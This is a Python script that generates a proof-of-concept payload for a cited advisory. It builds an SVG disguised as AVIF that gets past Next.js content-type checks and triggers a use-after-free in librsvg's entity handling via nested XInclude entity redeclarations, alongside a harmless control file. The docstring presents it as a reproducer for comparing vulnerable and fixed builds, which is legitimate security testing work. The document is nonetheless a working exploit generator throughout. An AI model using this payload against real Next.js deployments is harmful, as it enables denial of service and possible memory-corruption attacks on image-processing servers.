#!/usr/bin/env python3
"""Generate the GHSA-2464-fhr4-w9xw payload (SVG typed as AVIF by Next.js).

Writes two files into the given directory:

  avif-uaf-5-long.svg  -- the trigger: an SVG that starts with the XML comment
                          <!--ftypavif-->, so Next.js detectContentType() types it
                          image/avif (AVIF is not in BYPASS_TYPES) and hands it to
                          sharp -> libvips -> librsvg. The outer DTD declares five
                          entities whose replacement text is an <xi:include> of a
                          data: document that redeclares the SAME entity name with
                          a 200-byte value. librsvg's entity_insert() then frees
                          the xmlEntity libxml2's outer xmlCtxtParseEntity() is
                          still using (RUSTSEC-2026-0305).
  avif-control.svg     -- same <!--ftypavif--> prefix, no entities: must rasterize
                          on both the vulnerable and the fixed build.

Usage: python3 gen-payload.py [outdir]      (default: the script's own directory)
"""
import base64
import sys
from pathlib import Path

XINCLUDE_NS = "http://www.w3.org/2001/XInclude"
PREFIX = "<!--ftypavif-->"
ROOT = (
    '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xi="' + XINCLUDE_NS + '"'
    ' width="1" height="1">'
)


def b64(text: str) -> str:
    return "data:image/svg+xml;base64," + base64.b64encode(text.encode()).decode()


def include(href: str) -> str:
    return f'<xi:include xmlns:xi="{XINCLUDE_NS}" href="{href}" parse="xml"/>'


def inner_doc(name: str, value: str) -> str:
    return (
        f'<!DOCTYPE svg [<!ENTITY {name} "{value}">]>'
        '<svg xmlns="http://www.w3.org/2000/svg"/>'
    )


def trigger(k: int = 5, value: str = "A" * 199 + "Z") -> str:
    ents = "".join(
        f"  <!ENTITY e{i} '{include(b64(inner_doc('e' + str(i), value)))}'>\n"
        for i in range(k)
    )
    refs = "".join(f"&e{i};" for i in range(k))
    return PREFIX + "<!DOCTYPE svg [\n" + ents + "]>\n" + ROOT + refs + "\n</svg>\n"


def main() -> None:
    out = Path(sys.argv[1]) if len(sys.argv) > 1 else Path(__file__).resolve().parent
    out.mkdir(parents=True, exist_ok=True)
    (out / "avif-uaf-5-long.svg").write_text(trigger())
    (out / "avif-control.svg").write_text(
        PREFIX + ROOT + '<rect width="1" height="1"/></svg>'
    )
    for name in ("avif-uaf-5-long.svg", "avif-control.svg"):
        print(name, (out / name).stat().st_size, "bytes")


if __name__ == "__main__":
    main()
